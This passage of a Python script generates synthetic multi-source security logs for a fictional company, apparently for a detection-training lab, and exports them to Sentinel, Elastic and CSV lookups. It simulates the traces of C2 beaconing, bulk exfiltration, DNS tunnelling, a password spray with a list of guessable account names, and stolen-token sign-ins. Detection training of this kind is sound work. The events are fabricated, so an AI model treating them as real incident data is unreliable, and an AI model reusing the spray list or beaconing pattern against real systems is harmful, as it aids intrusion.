            self.f(t + timedelta(seconds=i * 22), "allow", ATK_SSH, R.randint(30000, 65000), WEB_PUBLIC, 22,
                   out=R.randint(2000, 4000), inn=R.randint(2000, 4000), app="ssh", rule="Allow-SSH-Web")
        self.f(self.t(1, 2, 26, 10), "allow", "10.10.3.10", 44120, C2, 80, out=310, inn=48211, app="web-browsing", rule="Allow-Server-Updates")
        # phishing payload download + beaconing (every 60s +/-3s)
        self.f(self.t(1, 9, 12, 46), "allow", "10.10.2.21", 50211, C2, 80, out=412, inn=245761, app="web-browsing")
        t, end = self.t(1, 9, 15, 10), self.t(1, 12, 0, 0)
        i = 0
        while t < end:
            bt = t + timedelta(seconds=R.randint(-3, 3))
            self.f(bt, "allow", "10.10.2.21", R.randint(49152, 65000), C2, 443, out=R.randint(380, 620), inn=R.randint(200, 900))
            t += timedelta(seconds=60)
            i += 1
        for k in range(5):
            self.f(self.t(1, 10, 15, 3) + timedelta(seconds=k * 30), "deny", "10.10.2.21", R.randint(49152, 65000), C2_ALT, 4444,
                   app="unknown", rule="Block-NonStd-Ports")
        # exfil: 12 large uploads
        t = self.t(1, 11, 20, 4)
        for k in range(12):
            self.f(t + timedelta(seconds=k * 70), "allow", "10.10.2.21", R.randint(49152, 65000), EXFIL, 443,
                   out=R.randint(148_000_000, 160_000_000), inn=R.randint(40_000, 90_000))

    # ------------------------------------------------ dns
    def dnsq(self, ts, client, q, qtype="A", rcode="NOERROR", ans=""):
        self.dns.append({"ts": ts, "dns_server": "WIN-DC01", "client_ip": client, "query": q, "qtype": qtype,
                         "rcode": rcode, "answer": ans})

    def dns_logs(self):
        for d in (0, 1):
            for user, _, _, _, ws, ip in USERS:
                pool = BENIGN_DOMAINS + (DEV_DOMAINS if user == "karan.mehta" else [])
                for _ in range(R.randint(75, 90)):
                    q, a = R.choice(pool)
                    self.dnsq(self.rt(d, 3.3, 13.5), ip, q, "A", "NOERROR", a)
                for _ in range(R.randint(2, 4)):
                    self.dnsq(self.rt(d, 3.3, 13.5), ip, "wpad.novatech.local", "A", "NXDOMAIN", "")
                if R.random() < 0.5:
                    self.dnsq(self.rt(d, 3.3, 13.5), ip, "www.gooogle.com", "A", "NXDOMAIN", "")
        self.dnsq(self.t(1, 9, 12, 45), "10.10.2.21", C2_DOMAIN, "A", "NOERROR", C2)
        alphabet = "abcdefghijklmnopqrstuvwxyz234567"
        t = self.t(1, 11, 0, 0)
        for i in range(300):
            label = "".join(R.choice(alphabet) for _ in range(R.randint(38, 56)))
            self.dnsq(t + timedelta(seconds=i * 6 + R.uniform(0, 2)), "10.10.2.21", f"{label}.t.{TUNNEL_DOMAIN}", "TXT", "NOERROR",
                      "".join(R.choice(alphabet) for _ in range(20)))

    # ------------------------------------------------ entra id / azure ad sign-ins
    def s(self, ts, upn, ip, city, state, cc, lat, lon, app, result, desc, client="Browser", os_="Windows10",
          browser="Edge 131.0.0", auth="multiFactorAuthentication", ca="success", ua=None):
        self.signin.append({"ts": ts, "UserPrincipalName": upn, "IPAddress": ip, "city": city, "state": state, "cc": cc,
                            "lat": lat, "lon": lon, "AppDisplayName": app, "ResultType": result, "ResultDescription": desc,
                            "ClientAppUsed": client, "os": os_, "browser": browser, "AuthenticationRequirement": auth,
                            "ConditionalAccessStatus": ca,
                            "UserAgent": ua or "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36 Edg/131.0.0.0"})

    def signins(self):
        BLR = ("Bengaluru", "Karnataka", "IN", 12.9716, 77.5946)
        apps = ["Office 365 Exchange Online", "Microsoft Teams", "Office 365 SharePoint Online"]
        for d in (0, 1):
            for user, *_ in USERS:
                upn = f"{user}@{UPN}"
                n = 3
                for k in range(n):
                    ts = self.rt(d, 3.3, 12)
                    if user == "anita.sharma" and d == 1:
                        ts = self.t(1, [3, 8, 12][k], [40, 55, 10][k], 10)
                    if R.random() < 0.15:
                        self.s(ts - timedelta(seconds=20), upn, OFFICE_EGRESS, *BLR, R.choice(apps), "50126",
                               "Invalid username or password or Invalid on-premise username or password.", ca="notApplied",
                               auth="singleFactorAuthentication")
                    self.s(ts, upn, OFFICE_EGRESS, *BLR, apps[k % 3], "0", "Success")
            self.s(self.rt(d, 4, 10), f"admin.it@{UPN}", OFFICE_EGRESS, *BLR, "Microsoft Azure Portal", "0", "Success")
            self.s(self.rt(d, 13, 15), f"karan.mehta@{UPN}", "106.51.77.12", "Mumbai", "Maharashtra", "IN", 19.0760, 72.8777,
                   "Microsoft Teams", "0", "Success", client="Mobile Apps and Desktop clients", os_="Android", browser="",
                   ua="Microsoft Teams/1.7.00 (Android 14)")
        # password spray (day 2 03:00 UTC)
        names = ["anita.sharma", "rahul.verma", "priya.nair", "karan.mehta", "sneha.iyer", "admin", "administrator",
                 "hr", "finance", "it.support", "accounts", "info", "sales", "test", "helpdesk", "ceo", "cfo",
                 "backup", "scanner", "reception", "payroll", "support"]
        real = {u[0] for u in USERS}
        t = self.t(1, 3, 0, 5)
        for i, n in enumerate(names):
            ok = n in real
            self.s(t + timedelta(seconds=i * 38 + R.randint(0, 6)), f"{n}@{UPN}", ATK_SPRAY, "Frankfurt am Main", "Hesse", "DE",
                   50.1109, 8.6821, "Office 365 Exchange Online", "50126" if ok else "50034",
                   "Invalid username or password or Invalid on-premise username or password." if ok else
                   "The user account does not exist in the novatech.example directory.",
                   client="Other clients", os_="", browser="", auth="singleFactorAuthentication", ca="notApplied",
                   ua="python-requests/2.31.0")
        # token theft / impossible travel for anita.sharma
        for k, (mm, app) in enumerate([(48, "Office 365 Exchange Online"), (49, "Office 365 SharePoint Online"),
                                       (52, "Office 365 Exchange Online")]):
            self.s(self.t(1, 9, mm, 30), f"anita.sharma@{UPN}", TOKEN_THEFT_IP, "Amsterdam", "North Holland", "NL",
                   52.3676, 4.9041, app, "0", "Success", os_="Linux", browser="Firefox 128.0",
                   auth="singleFactorAuthentication", ca="notApplied",
                   ua="Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0")


# ---------------------------------------------------------------- writers
def sort_all(g):
    g.win.sort(key=lambda e: e["TimeCreated"]); g.sysmon.sort(key=lambda e: e["UtcTime"])
    for lst in (g.auth, g.web, g.fw, g.dns, g.signin):
        lst.sort(key=lambda e: e["ts"])


def write_raw(g, out):
    os.makedirs(out, exist_ok=True)
    with open(f"{out}/windows_security.json", "w") as fh:
        for e in g.win:
            fh.write(json.dumps({**e, "TimeCreated": iso(e["TimeCreated"])}) + "\n")
    with open(f"{out}/sysmon.json", "w") as fh:
        for e in g.sysmon:
            u = e["UtcTime"]
            fh.write(json.dumps({**e, "UtcTime": u.strftime("%Y-%m-%d %H:%M:%S.") + f"{u.microsecond // 1000:03d}"}) + "\n")
    with open(f"{out}/auth.log", "w") as fh:
        for e in g.auth:
            pid = f"[{e['pid']}]" if e["pid"] else ""
            ts = e["ts"].strftime("%Y-%m-%dT%H:%M:%S.") + f"{e['ts'].microsecond:06d}+00:00"
            fh.write(f"{ts} {e['host']} {e['prog']}{pid}: {e['msg']}\n")
    with open(f"{out}/nginx_access.log", "w") as fh:
        for e in g.web:
            ts = e["ts"].strftime("%d/%b/%Y:%H:%M:%S +0000")
            fh.write(f'{e["ip"]} - - [{ts}] "{e["method"]} {e["uri"]} HTTP/1.1" {e["status"]} {e["bytes"]} "{e["ref"]}" "{e["ua"]}"\n')
    with open(f"{out}/firewall.log", "w") as fh:
        for e in g.fw:
            fh.write(f'{iso(e["ts"], False)} fw-edge-01 action={e["action"]} src_ip={e["src_ip"]} src_port={e["src_port"]} '
                     f'dst_ip={e["dst_ip"]} dst_port={e["dst_port"]} proto={e["proto"]} bytes_out={e["bytes_out"]} '
                     f'bytes_in={e["bytes_in"]} app={e["app"]} rule="{e["rule"]}"\n')
    with open(f"{out}/dns.csv", "w", newline="") as fh:
        w = csv.writer(fh)
        w.writerow(["timestamp", "dns_server", "client_ip", "query", "qtype", "rcode", "answer"])
        for e in g.dns:
            w.writerow([iso(e["ts"]), e["dns_server"], e["client_ip"], e["query"], e["qtype"], e["rcode"], e["answer"]])
    with open(f"{out}/azure_signin.json", "w") as fh:
        for e in g.signin:
            fh.write(json.dumps(signin_row(e)) + "\n")


def signin_row(e):
    return {"TimeGenerated": iso(e["ts"]), "UserPrincipalName": e["UserPrincipalName"],
            "UserDisplayName": e["UserPrincipalName"].split("@")[0].replace(".", " ").title(),
            "IPAddress": e["IPAddress"], "Location": e["cc"],
            "LocationDetails": {"city": e["city"], "state": e["state"], "countryOrRegion": e["cc"],
                                "geoCoordinates": {"latitude": e["lat"], "longitude": e["lon"]}},
            "AppDisplayName": e["AppDisplayName"], "ClientAppUsed": e["ClientAppUsed"],
            "ResultType": e["ResultType"], "ResultDescription": e["ResultDescription"],
            "DeviceDetail": {"operatingSystem": e["os"], "browser": e["browser"]},
            "AuthenticationRequirement": e["AuthenticationRequirement"],
            "ConditionalAccessStatus": e["ConditionalAccessStatus"], "UserAgent": e["UserAgent"]}


# ---- Sentinel-shaped tables
def write_sentinel(g, out):
    os.makedirs(out, exist_ok=True)
    def dump(name, rows):
        with open(f"{out}/{name}.json", "w") as fh:
            for r in rows:
                fh.write(json.dumps(r) + "\n")
    sec, evt = [], []
    for e in g.win:
        if e["EventID"] == 7045:
            xml = ("<EventData><Data Name=\"ServiceName\">{ServiceName}</Data><Data Name=\"ImagePath\">{ImagePath}</Data>"
                   "<Data Name=\"ServiceType\">{ServiceType}</Data><Data Name=\"StartType\">{StartType}</Data>"
                   "<Data Name=\"AccountName\">{AccountName}</Data></EventData>").format(**e)
            evt.append({"TimeGenerated": iso(e["TimeCreated"]), "Computer": e["Computer"], "EventLog": "System",
                        "Source": "Service Control Manager", "EventID": 7045, "EventLevelName": "Information",
                        "RenderedDescription": f"A service was installed in the system. Service Name: {e['ServiceName']} Service File Name: {e['ImagePath']}",
                        "EventData": xml})
            continue
        row = {"TimeGenerated": iso(e["TimeCreated"]), "Computer": e["Computer"], "EventID": e["EventID"],
               "Activity": f"{e['EventID']} - {ACTIVITY[e['EventID']]}", "Channel": "Security",
               "EventSourceName": "Microsoft-Windows-Security-Auditing"}
        for k, v in e.items():
            if k in ("TimeCreated", "Computer", "EventID", "Channel", "Provider", "Keywords"):
                continue
            row[k] = v
        tu, su = e.get("TargetUserName"), e.get("SubjectUserName")
        if tu and e["EventID"] in (4624, 4625, 4648):
            row["TargetAccount"] = f"{DOMAIN}\\{tu}"
            row["Account"] = row["TargetAccount"]
        elif su:
            row["SubjectAccount"] = f"{DOMAIN}\\{su}"
            row["Account"] = row["SubjectAccount"]
        if e["EventID"] in (4720,):
            row["TargetAccount"] = f"{DOMAIN}\\{tu}"
        if "LogonType" in e:
            row["LogonTypeName"] = f"{e['LogonType']} - {LOGON_TYPE_NAME[e['LogonType']]}"
        if e["EventID"] == 4688:
            row["Process"] = e["NewProcessName"].split("\\")[-1]
        sec.append(row)
    dump("SecurityEvent", sec)
    dump("Event", evt)
    dump("Sysmon_CL", [{"TimeGenerated": e["UtcTime"].strftime("%Y-%m-%dT%H:%M:%S.") + f"{e['UtcTime'].microsecond // 1000:03d}Z",
                        **{k: v for k, v in e.items() if k != "UtcTime"}} for e in g.sysmon])
    sev = {"Failed": "info", "Invalid": "info", "Accepted": "info"}
    dump("Syslog", [{"TimeGenerated": e["ts"].strftime("%Y-%m-%dT%H:%M:%S.") + f"{e['ts'].microsecond // 1000:03d}Z",
                     "Computer": e["host"], "HostName": e["host"], "HostIP": SERVERS[e["host"]],
                     "Facility": "cron" if e["prog"] == "CRON" else "authpriv", "SeverityLevel": "info",
                     "ProcessName": e["prog"], "ProcessID": e["pid"], "SyslogMessage": e["msg"]} for e in g.auth])
    dump("Nginx_CL", [{"TimeGenerated": iso(e["ts"], False), "Computer": "web-prod-01",
                       "FilePath": "/var/log/nginx/access.log",
                       "RawData": f'{e["ip"]} - - [{e["ts"].strftime("%d/%b/%Y:%H:%M:%S +0000")}] "{e["method"]} {e["uri"]} HTTP/1.1" {e["status"]} {e["bytes"]} "{e["ref"]}" "{e["ua"]}"'}
                      for e in g.web])
    dump("CommonSecurityLog", [{"TimeGenerated": iso(e["ts"], False), "DeviceVendor": "NovaFW", "DeviceProduct": "EdgeFW",
                                "Computer": "fw-edge-01", "DeviceAction": e["action"], "SourceIP": e["src_ip"],
                                "SourcePort": e["src_port"], "DestinationIP": e["dst_ip"], "DestinationPort": e["dst_port"],
                                "Protocol": e["proto"].upper(), "SentBytes": e["bytes_out"], "ReceivedBytes": e["bytes_in"],
                                "ApplicationProtocol": e["app"], "DeviceCustomString1": e["rule"],
                                "DeviceCustomString1Label": "RuleName", "Activity": "TRAFFIC"} for e in g.fw])
    dump("DnsEvents", [{"TimeGenerated": iso(e["ts"]), "Computer": e["dns_server"], "ClientIP": e["client_ip"],
                        "Name": e["query"], "QueryType": e["qtype"], "ResultCode": 0 if e["rcode"] == "NOERROR" else 3,
                        "IPAddresses": e["answer"], "SubType": "LookupQuery"} for e in g.dns])
    dump("SigninLogs", [signin_row(e) for e in g.signin])
    write_adx_schema(out)


def write_adx_schema(out):
    """KQL control commands that create every table with the right column types
    (Azure Data Explorer free cluster / any Kusto database)."""
    def kusto_type(col, vals):
        if col == "TimeGenerated":
            return "datetime"
        vals = [v for v in vals if v is not None]
        if vals and all(isinstance(v, dict) for v in vals):
            return "dynamic"
        if vals and all(isinstance(v, int) and not isinstance(v, bool) for v in vals):
            return "long"
        if vals and all(isinstance(v, (int, float)) and not isinstance(v, bool) for v in vals):
            return "real"
        return "string"
    lines = ["// Run these in the Azure Data Explorer query window (one command at a time, or select all + Run).",
             "// Then use Get data -> Local file -> existing table -> JSON to load each sentinel/<Table>.json file.", ""]
    for f in sorted(os.listdir(out)):
        if not f.endswith(".json"):
            continue
        table = f[:-5]
        cols = {}
        for line in open(os.path.join(out, f)):
            for k, v in json.loads(line).items():
                cols.setdefault(k, []).append(v)
        spec = ", ".join(f"['{c}']:{kusto_type(c, v)}" if not c.isidentifier() else f"{c}:{kusto_type(c, v)}"
                         for c, v in cols.items())
        lines.append(f".create-merge table {table} ({spec})")
        lines.append("")
    lines += ["// Lookup tables (load lookups/*.csv with Get data -> CSV, 'first row is header')",
              ".create-merge table ThreatIntel (indicator:string, indicator_type:string, threat:string, confidence:long, source:string)", "",
              ".create-merge table Assets (host:string, ip:string, owner:string, department:string, criticality:string, os:string)", "",
              ".create-merge table Users (user:string, full_name:string, department:string, title:string, upn:string, is_admin:string, primary_host:string)", ""]
    with open(os.path.join(out, "adx_create_tables.kql"), "w") as fh:
        fh.write("\n".join(lines))


# ---- Elastic ECS bulk
def ecs_docs(g):
    for e in g.win:
        eid = e["EventID"]
        d = {"@timestamp": iso(e["TimeCreated"]), "event": {"code": str(eid), "provider": e["Provider"],
             "action": ACTIVITY[eid].rstrip(".")}, "host": {"name": e["Computer"]},
             "winlog": {"channel": e["Channel"], "event_id": eid,
                        "event_data": {k: (str(v) if not isinstance(v, str) else v) for k, v in e.items()
                                       if k not in ("TimeCreated", "Computer", "Channel", "Provider", "EventID", "Keywords")}},
             "message": ACTIVITY[eid]}
        if eid in (4624, 4625):
            d["event"]["category"] = ["authentication"]
            d["event"]["outcome"] = "success" if eid == 4624 else "failure"
            d["user"] = {"name": e["TargetUserName"], "domain": e["TargetDomainName"]}
            if e["IpAddress"] not in ("-",):
                d["source"] = {"ip": e["IpAddress"]}
        elif eid == 4688:
            d["event"]["category"] = ["process"]
            d["user"] = {"name": e["SubjectUserName"]}
            d["process"] = {"executable": e["NewProcessName"], "name": e["NewProcessName"].split("\\")[-1],
                            "command_line": e["CommandLine"],
                            "parent": {"executable": e["ParentProcessName"], "name": e["ParentProcessName"].split("\\")[-1]}}
        elif eid == 7045:
            d["service"] = {"name": e["ServiceName"]}
        elif "SubjectUserName" in e:
            d["user"] = {"name": e["SubjectUserName"]}
            if eid == 4720:
                d["user"]["target"] = {"name": e["TargetUserName"]}
            if eid == 4728:
                d["group"] = {"name": e["TargetUserName"]}
        yield "novatech-windows", d
    for e in g.sysmon:
        u = e["UtcTime"]
        d = {"@timestamp": u.strftime("%Y-%m-%dT%H:%M:%S.") + f"{u.microsecond // 1000:03d}Z",
             "event": {"code": str(e["EventID"]), "provider": "Microsoft-Windows-Sysmon"}, "host": {"name": e["Computer"]},
             "winlog": {"channel": e["Channel"], "event_data": {k: str(v) for k, v in e.items() if k not in ("UtcTime", "Computer", "Channel")}}}
        if "User" in e:
            d["user"] = {"name": e["User"].split("\\")[-1], "domain": DOMAIN}
        img = e.get("Image") or e.get("SourceImage")
        if img:
            d["process"] = {"executable": img, "name": img.split("\\")[-1]}
        if e["EventID"] == 1:
            d["process"]["command_line"] = e["CommandLine"]; d["process"]["pid"] = e["ProcessId"]
            d["process"]["parent"] = {"executable": e["ParentImage"], "name": e["ParentImage"].split("\\")[-1],
                                      "command_line": e["ParentCommandLine"]}
            d["process"]["hash"] = {"sha256": e["Hashes"].split("=")[1].lower()}
            d["event"]["category"] = ["process"]
        if e["EventID"] == 3:
            d["source"] = {"ip": e["SourceIp"], "port": e["SourcePort"]}
            d["destination"] = {"ip": e["DestinationIp"], "port": e["DestinationPort"]}
            d["event"]["category"] = ["network"]
        if e["EventID"] == 11:
            d["file"] = {"path": e["TargetFilename"]}
        if e["EventID"] == 13:
            d["registry"] = {"path": e["TargetObject"], "data": {"strings": [e["Details"]]}}
        if e["EventID"] == 22:
            d["dns"] = {"question": {"name": e["QueryName"]}}
        yield "novatech-sysmon", d
    import re
    for e in g.auth:
        d = {"@timestamp": e["ts"].strftime("%Y-%m-%dT%H:%M:%S.") + f"{e['ts'].microsecond // 1000:03d}Z",
             "host": {"name": e["host"], "ip": SERVERS[e["host"]]}, "process": {"name": e["prog"]},
             "message": e["msg"], "log": {"file": {"path": "/var/log/auth.log"}}}
        if e["pid"]:
            d["process"]["pid"] = e["pid"]
        m = re.match(r"(Failed|Accepted) (password|publickey) for (invalid user )?(\S+) from (\S+) port (\d+)", e["msg"])
        if m:
            d["event"] = {"category": ["authentication"], "outcome": "success" if m[1] == "Accepted" else "failure",
                          "action": "ssh_login"}
            d["user"] = {"name": m[4]}
            d["source"] = {"ip": m[5], "port": int(m[6])}
            d["system"] = {"auth": {"ssh": {"event": m[1], "method": m[2]}}}
        m = re.match(r"Invalid user (\S+) from (\S+) port (\d+)", e["msg"])
        if m:
            d["event"] = {"category": ["authentication"], "outcome": "failure", "action": "ssh_invalid_user"}
            d["user"] = {"name": m[1]}; d["source"] = {"ip": m[2], "port": int(m[3])}
            d["system"] = {"auth": {"ssh": {"event": "Invalid"}}}
        m = re.match(r"(\S+) : TTY=(\S+) ; PWD=(\S+) ; USER=(\S+) ; COMMAND=(.*)", e["msg"])
        if m:
            d["user"] = {"name": m[1], "effective": {"name": m[4]}}
            d["system"] = {"auth": {"sudo": {"tty": m[2], "pwd": m[3], "command": m[5]}}}
            d["event"] = {"category": ["process"], "action": "sudo"}
        m = re.match(r"new user: name=(\w+)", e["msg"])
        if m:
            d["event"] = {"category": ["iam"], "type": ["user", "creation"], "action": "user_created"}
            d["user"] = {"name": m[1]}
        yield "novatech-linux", d
    for e in g.web:
        path, _, q = e["uri"].partition("?")
        d = {"@timestamp": iso(e["ts"], False), "source": {"ip": e["ip"]}, "host": {"name": "web-prod-01"},
             "http": {"request": {"method": e["method"], "referrer": e["ref"]}, "response": {"status_code": e["status"], "body": {"bytes": e["bytes"]}}},
             "url": {"original": e["uri"], "path": path}, "user_agent": {"original": e["ua"]},
             "event": {"category": ["web"], "dataset": "nginx.access"}}
        if q:
            d["url"]["query"] = q
        yield "novatech-web", d
    for e in g.fw:
        yield "novatech-firewall", {"@timestamp": iso(e["ts"], False), "observer": {"name": "fw-edge-01", "type": "firewall"},
                                    "event": {"action": e["action"], "category": ["network"], "outcome": "success" if e["action"] == "allow" else "failure"},
                                    "source": {"ip": e["src_ip"], "port": e["src_port"], "bytes": e["bytes_out"]},
                                    "destination": {"ip": e["dst_ip"], "port": e["dst_port"], "bytes": e["bytes_in"]},
                                    "network": {"transport": e["proto"], "application": e["app"], "bytes": e["bytes_out"] + e["bytes_in"]},
                                    "rule": {"name": e["rule"]}}
    for e in g.dns:
        parts = e["query"].split(".")
        d = {"@timestamp": iso(e["ts"]), "source": {"ip": e["client_ip"]}, "host": {"name": e["dns_server"]},
             "dns": {"question": {"name": e["query"], "type": e["qtype"], "registered_domain": ".".join(parts[-2:])},
                     "response_code": e["rcode"]}, "event": {"category": ["network"], "dataset": "dns"}}
        if e["answer"] and e["qtype"] == "A":
            d["dns"]["resolved_ip"] = [e["answer"]]
        yield "novatech-dns", d
    for e in g.signin:
        yield "novatech-signin", {"@timestamp": iso(e["ts"]), "user": {"name": e["UserPrincipalName"]},
                                  "source": {"ip": e["IPAddress"], "geo": {"city_name": e["city"], "country_iso_code": e["cc"],
                                                                           "location": {"lat": e["lat"], "lon": e["lon"]}}},
                                  "event": {"category": ["authentication"], "outcome": "success" if e["ResultType"] == "0" else "failure"},
                                  "azure": {"signinlogs": {"result_type": e["ResultType"], "result_description": e["ResultDescription"],
                                                           "app_display_name": e["AppDisplayName"], "client_app_used": e["ClientAppUsed"],
                                                           "authentication_requirement": e["AuthenticationRequirement"]}},
                                  "user_agent": {"original": e["UserAgent"]}}


def write_elastic(g, out, lookups):
    os.makedirs(out, exist_ok=True)
    with open(f"{out}/novatech_bulk.ndjson", "w") as fh:
        for idx, doc in ecs_docs(g):
            fh.write(json.dumps({"index": {"_index": idx}}) + "\n" + json.dumps(doc) + "\n")
    with open(f"{out}/lookups_bulk.ndjson", "w") as fh:
        for r in lookups["threat_intel"]:
            fh.write(json.dumps({"index": {"_index": "novatech-threatintel"}}) + "\n" + json.dumps(
                {"indicator": r[0], "indicator_type": r[1], "threat": r[2], "confidence": int(r[3]), "source": r[4]}) + "\n")
        for r in lookups["assets"]:
            fh.write(json.dumps({"index": {"_index": "novatech-assets"}}) + "\n" + json.dumps(
                {"host.name": r[0], "host.ip": r[1], "owner": r[2], "department": r[3], "criticality": r[4], "os": r[5]}) + "\n")


def build_lookups(out):
    os.makedirs(out, exist_ok=True)
    assets = [(ws, ip, u, dept, "medium", "Windows 11") for u, _, dept, _, ws, ip in USERS]
    assets[1] = (assets[1][0], assets[1][1], assets[1][2], assets[1][3], "high", "Windows 11")
    assets += [("WIN-DC01", "10.10.1.10", "admin.it", "IT", "critical", "Windows Server 2022"),
               ("WIN-FS01", "10.10.1.20", "admin.it", "IT", "critical", "Windows Server 2022"),
               ("web-prod-01", "10.10.3.10", "rahul.verma", "IT", "high", "Ubuntu 24.04"),
               ("db-prod-01", "10.10.3.20", "rahul.verma", "IT", "critical", "Ubuntu 24.04")]
    users = [(u, n, dept, title, f"{u}@{UPN}", "no", ws) for u, n, dept, title, ws, _ in USERS]
    users += [("admin.it", "Rahul Verma (admin)", "IT", "Privileged account", f"admin.it@{UPN}", "yes", "WS-RAHUL"),
              ("svc_backup", "Backup service", "IT", "Service account", "", "yes", "WIN-FS01"),
              ("deploy", "Deploy (linux)", "Engineering", "CI deploy account", "", "no", "web-prod-01")]
    ti = [(C2, "ip", "C2 server (beacon)", "90", "internal-ir"),
          (EXFIL, "ip", "Exfiltration endpoint", "80", "internal-ir"),
          (ATK_SSH, "ip", "SSH brute-force source", "75", "abuse-feed"),
          (ATK_WEB, "ip", "Web scanner / SQLi", "70", "abuse-feed"),
          (ATK_RDP, "ip", "RDP brute-force source", "75", "abuse-feed"),
          ("198.51.100.250", "ip", "Tor exit node", "40", "abuse-feed"),
          (C2_DOMAIN, "domain", "Malware download domain", "85", "phish-feed"),
          (TUNNEL_DOMAIN, "domain", "DNS tunnelling domain", "80", "internal-ir"),
          ("free-gift-cards.example", "domain", "Phishing site", "60", "phish-feed"),
          (sha("C:\\Users\\anita.sharma\\AppData\\Roaming\\svchost-upd.exe".lower()).lower(), "sha256", "Loader implant", "95", "internal-ir")]
    for name, hdr, rows in (("assets", ["host", "ip", "owner", "department", "criticality", "os"], assets),
                            ("users", ["user", "full_name", "department", "title", "upn", "is_admin", "primary_host"], users),
                            ("threat_intel", ["indicator", "indicator_type", "threat", "confidence", "source"], ti)):
        with open(f"{out}/{name}.csv", "w", newline="") as fh:
            w = csv.writer(fh); w.writerow(hdr); w.writerows(rows)
    return {"assets": assets, "users": users, "threat_intel": ti}


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--start", default="2026-03-10", help="UTC date of day 1 (baseline). Day 2 is the attack day.")
    ap.add_argument("--out", default=HERE)
    a = ap.parse_args()
    start = datetime.strptime(a.start, "%Y-%m-%d").replace(tzinfo=timezone.utc)
    g = Gen(start)
    g.windows_baseline(); g.windows_attacks(); g.linux(); g.nginx(); g.firewall(); g.dns_logs(); g.signins()
    sort_all(g)
    lk = build_lookups(f"{a.out}/lookups")
    app_lookups = f"{a.out}/splunk_app/novatech_lab/lookups"
    if os.path.isdir(os.path.dirname(app_lookups)):
        import shutil
        os.makedirs(app_lookups, exist_ok=True)
        for f in os.listdir(f"{a.out}/lookups"):
            shutil.copy(f"{a.out}/lookups/{f}", app_lookups)
    write_raw(g, f"{a.out}/raw")
    write_sentinel(g, f"{a.out}/sentinel")
    write_elastic(g, f"{a.out}/elastic", lk)
    for n, l in (("windows", g.win), ("sysmon", g.sysmon), ("auth.log", g.auth), ("nginx", g.web), ("firewall", g.fw),
                 ("dns", g.dns), ("signin", g.signin)):
        print(f"{n:10s} {len(l):6d} events")
    return g


if __name__ == "__main__":
    main()
